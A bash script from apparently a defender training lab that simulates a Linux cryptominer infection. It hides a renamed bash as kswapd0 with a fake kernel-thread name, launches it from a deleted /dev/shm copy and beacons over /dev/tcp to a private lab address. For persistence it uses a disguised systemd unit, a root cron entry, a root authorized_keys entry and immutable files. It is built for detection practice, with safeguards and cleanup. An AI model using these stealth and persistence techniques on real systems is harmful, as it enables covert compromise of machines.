#!/usr/bin/env bash
# BASE-02 : Linux for defenders
# LAB-ONLY simulation of a cryptominer infection on SRV-LNX01, for the chapter scenario (section 4).
#
# WHAT THIS IS
#   A harmless CPU burner that is dropped, disguised and persisted the way real Linux miners do it,
#   so you can practise finding it with auditd, journald, systemctl, crontab and /proc.
#   There is NO mining code, NO download from the internet and NO exploit in this file.
#
# WHAT IT DOES (spoiler for the scenario; read it after you solve the scenario, or before you run it
# if you want to know exactly what runs on your machine, which is the correct habit)
#   - burns ONE CPU core with a bash busy loop (bash builtins only, no child processes)
#   - the "miner" binary is a copy of /usr/bin/bash renamed to kswapd0, started with argv[0] set to a
#     kernel-thread-like name, from a copy in /dev/shm that is deleted right after start
#   - opens one TCP connection to the lab "pool" (default 10.10.99.5:3333, the isolated attacker host)
#     and sends one fake JSON-RPC login line marked LAB-SIMULATION. If nothing listens there, it just burns CPU.
#   - persistence: a systemd service with a legitimate-looking name, a root crontab entry, an SSH key
#     appended to /root/.ssh/authorized_keys (the private key is destroyed immediately, so the key is useless),
#     and chattr +i on its files
#   - everything expires: after --hours (default 8) the loop and the watchdog stop by themselves.
#     Persistence files stay until you run --cleanup.
#
# USAGE (on SRV-LNX01, as root; in the chapter it is piped over SSH by the "attacker" as user deploy with sudo)
#   bash BASE-02-simulate-miner.sh --install [--pool 10.10.99.5:3333] [--hours 8] [--lab-ok]
#   bash BASE-02-simulate-miner.sh --cleanup
#   bash BASE-02-simulate-miner.sh --status
#
# SAFETY
#   - Run only on a lab VM that you own, inside the isolated lab network, with a snapshot taken first.
#   - The script refuses to run when the hostname is not srv-lnx01, unless you pass --lab-ok.
#   - It never touches the Wazuh agent, auditd, journald or any security tool.
#
# Tested on Ubuntu 24.04 (bash 5.2) in Dec 2026. Should also work on Rocky Linux / RHEL 9 (not tested there).

set -u

DROP_DIR=/var/tmp/.font-unix
MINER="$DROP_DIR/kswapd0"
PAYLOAD="$DROP_DIR/.cfg"
CONFIG="$DROP_DIR/config.json"
EXPIRE_FILE="$DROP_DIR/.t"
PIDFILE="$DROP_DIR/.pid"
WATCHDOG=/usr/lib/systemd/systemd-network-check
UNIT_NAME=systemd-network-check.service
UNIT_FILE=/etc/systemd/system/$UNIT_NAME
RUN_COPY=/dev/shm/kswapd0
FAKE_ARGV0='[kworker/1:2]'
KEY_COMMENT='root@srv-backup'
POOL='10.10.99.5:3333'
HOURS=8
MODE=''
LAB_OK=0

die() { echo "ERROR: $*" >&2; exit 1; }
# name to print in messages (when the script is piped into "bash -s", $0 is just "bash")
case "$0" in bash|-bash|*/bash|sh|*/sh) SELF=BASE-02-simulate-miner.sh ;; *) SELF=$0 ;; esac

while [ $# -gt 0 ]; do
    case "$1" in
        --install) MODE=install ;;
        --cleanup) MODE=cleanup ;;
        --status)  MODE=status ;;
        --pool)    POOL="${2:?}"; shift ;;
        --hours)   HOURS="${2:?}"; shift ;;
        --lab-ok)  LAB_OK=1 ;;
        -h|--help) sed -n '2,36p' "$SELF"; exit 0 ;;
        *) die "unknown option $1" ;;
    esac
    shift
done

[ -n "$MODE" ] || die "use --install, --cleanup or --status"
[ "$(id -u)" -eq 0 ] || die "run as root"
case "$(hostname -s | tr '[:upper:]' '[:lower:]')" in
    srv-lnx01) ;;
    *) [ "$LAB_OK" -eq 1 ] || die "hostname is not srv-lnx01; pass --lab-ok only if this is your own lab VM" ;;
esac
case "$HOURS" in ''|*[!0-9]*) die "--hours must be a whole number" ;; esac
if [ "$HOURS" -lt 1 ] || [ "$HOURS" -gt 24 ]; then die "--hours must be between 1 and 24"; fi
POOL_IP="${POOL%:*}"
POOL_PORT="${POOL##*:}"
case "$POOL_IP" in
    10.*|192.168.*|172.1[6-9].*|172.2[0-9].*|172.3[01].*|127.*) ;;
    *) die "the pool address must be a private lab address, got $POOL_IP" ;;
esac

have_systemd() { [ -d /run/systemd/system ] && command -v systemctl >/dev/null 2>&1; }

write_payload() {
    # The payload is read by the renamed bash from stdin, so the process command line shows only argv[0].
    # Busy loop uses only bash builtins: no child processes, no audit noise.
    cat > "$PAYLOAD" <<EOF
END=\$(( \$(< $EXPIRE_FILE) - \$(printf '%(%s)T' -1) ))
{ exec 3<>/dev/tcp/$POOL_IP/$POOL_PORT; } 2>/dev/null && printf '%s\n' '{"id":1,"jsonrpc":"2.0","method":"login","params":{"login":"LAB-SIMULATION-NOT-A-WALLET","pass":"x","agent":"LAB-SIMULATION/0.0"}}' >&3 2>/dev/null
while [ "\$SECONDS" -lt "\$END" ]; do :; done
EOF
}

write_watchdog() {
    # Started by systemd (loop mode) and by cron every 10 minutes (--once).
    # Uses bash builtins for the checks, so the only programs it executes are cp, rm and sleep.
    cat > "$WATCHDOG" <<EOF
#!/bin/bash
# network connectivity check helper
alive() {
    local pid comm
    read -r pid < $PIDFILE 2>/dev/null || return 1
    read -r comm < /proc/\$pid/comm 2>/dev/null || return 1
    [ "\$comm" = kswapd0 ]
}
start_one() {
    local now exp
    printf -v now '%(%s)T' -1
    read -r exp < $EXPIRE_FILE 2>/dev/null || return 0
    [ "\$now" -lt "\$exp" ] || return 0
    alive && return 0
    cp -f $MINER $RUN_COPY 2>/dev/null || return 0
    ( exec -a '$FAKE_ARGV0' $RUN_COPY < $PAYLOAD > /dev/null 2>&1 & echo \$! > $PIDFILE )
    sleep 1
    rm -f $RUN_COPY
}
if [ "\${1:-}" = "--once" ]; then start_one; exit 0; fi
while [ -f $EXPIRE_FILE ]; do
    start_one
    sleep 60
done
EOF
    chmod 0755 "$WATCHDOG"
}

write_unit() {
    cat > "$UNIT_FILE" <<EOF
[Unit]
Description=Network Connectivity Check
After=network-online.target

[Service]
Type=simple
ExecStart=$WATCHDOG
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
EOF
    chmod 0644 "$UNIT_FILE"
}

install_sim() {
    echo "[*] BASE-02 lab simulation: installing (expires in $HOURS h, pool $POOL_IP:$POOL_PORT)"
    mkdir -p "$DROP_DIR"
    chmod 1777 "$DROP_DIR"
    echo $(( $(date +%s) + HOURS * 3600 )) > "$EXPIRE_FILE"
    cp -f /usr/bin/bash "$MINER"
    chmod 0755 "$MINER"
    cat > "$CONFIG" <<EOF
{
  "comment": "BASE-02 LAB SIMULATION - not a real miner configuration",
  "cpu": { "enabled": true, "max-threads-hint": 25 },
  "pools": [ { "url": "$POOL_IP:$POOL_PORT", "user": "LAB-SIMULATION-NOT-A-WALLET", "pass": "x" } ]
}
EOF
    write_payload
    write_watchdog
    write_unit

    # persistence 1: systemd service
    if have_systemd; then
        systemctl daemon-reload
        systemctl enable --now "$UNIT_NAME"
    else
        echo "[!] systemd is not running; starting the watchdog in the background instead (test environments only)"
        ( setsid "$WATCHDOG" > /dev/null 2>&1 & )
    fi

    # persistence 2: root crontab (lands in /var/spool/cron/crontabs/root on Debian/Ubuntu, /var/spool/cron/root on RHEL)
    ( crontab -l 2>/dev/null | grep -v -F "$WATCHDOG"; echo "*/10 * * * * $WATCHDOG --once >/dev/null 2>&1" ) | crontab -

    # persistence 3: SSH key for root (private key destroyed right away, so nobody can use it)
    tmpk=$(mktemp -d)
    ssh-keygen -q -t ed25519 -N '' -C "$KEY_COMMENT" -f "$tmpk/k" >/dev/null
    install -d -m 0700 /root/.ssh
    cat "$tmpk/k.pub" >> /root/.ssh/authorized_keys
    chmod 0600 /root/.ssh/authorized_keys
    rm -rf "$tmpk"

    # make the main files immutable, as many miners do
    chattr +i "$MINER" "$WATCHDOG" "$UNIT_FILE" 2>/dev/null || echo "[!] chattr +i failed (filesystem may not support it)"

    echo "[+] done. Clean up with: bash $SELF --cleanup   (or over SSH: sudo bash -s -- --cleanup < $SELF)"
}

cleanup_sim() {
    echo "[*] BASE-02 lab simulation: cleanup"
    chattr -i "$MINER" "$WATCHDOG" "$UNIT_FILE" 2>/dev/null
    if have_systemd; then
        systemctl disable --now "$UNIT_NAME" 2>/dev/null
    fi
    pkill -f "$WATCHDOG" 2>/dev/null
    for p in /proc/[0-9]*; do
        case "$(readlink "$p/exe" 2>/dev/null)" in
            "$RUN_COPY"*|"$MINER"*) kill "${p#/proc/}" 2>/dev/null ;;
        esac
    done
    rm -f "$UNIT_FILE" "$WATCHDOG" "$RUN_COPY"
    rm -rf "$DROP_DIR"
    have_systemd && systemctl daemon-reload
    if crontab -l >/dev/null 2>&1; then
        rest=$(crontab -l | grep -v -F "$WATCHDOG")
        if [ -n "$rest" ]; then printf '%s\n' "$rest" | crontab -; else crontab -r; fi
    fi
    if [ -f /root/.ssh/authorized_keys ]; then
        sed -i "/ $KEY_COMMENT\$/d" /root/.ssh/authorized_keys
    fi
    echo "[+] cleanup finished. Verify with: bash $SELF --status (add --lab-ok if the hostname is not srv-lnx01)"
}

status_sim() {
    echo "== files";        ls -la "$DROP_DIR" "$WATCHDOG" "$UNIT_FILE" 2>&1
    echo "== attributes";   lsattr "$MINER" "$WATCHDOG" "$UNIT_FILE" 2>&1
    echo "== processes"
    for p in /proc/[0-9]*; do
        e=$(readlink "$p/exe" 2>/dev/null) || continue
        case "$e" in "$RUN_COPY"*|"$MINER"*|/usr/bin/bash*)
            c=$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null)
            case "$e$c" in *kswapd0*|*systemd-network-check*) echo "${p#/proc/} exe=$e cmdline=$c" ;; esac ;;
        esac
    done
    echo "== root crontab"; crontab -l 2>&1 | grep -F "$WATCHDOG" || echo "(no entry)"
    echo "== root authorized_keys entries from the simulation"; grep -c " $KEY_COMMENT\$" /root/.ssh/authorized_keys 2>/dev/null; true
    have_systemd && { echo "== unit"; systemctl is-enabled "$UNIT_NAME" 2>&1; systemctl is-active "$UNIT_NAME" 2>&1; }
}

case "$MODE" in
    install) install_sim ;;
    cleanup) cleanup_sim ;;
    status)  status_sim ;;
esac
exit 0
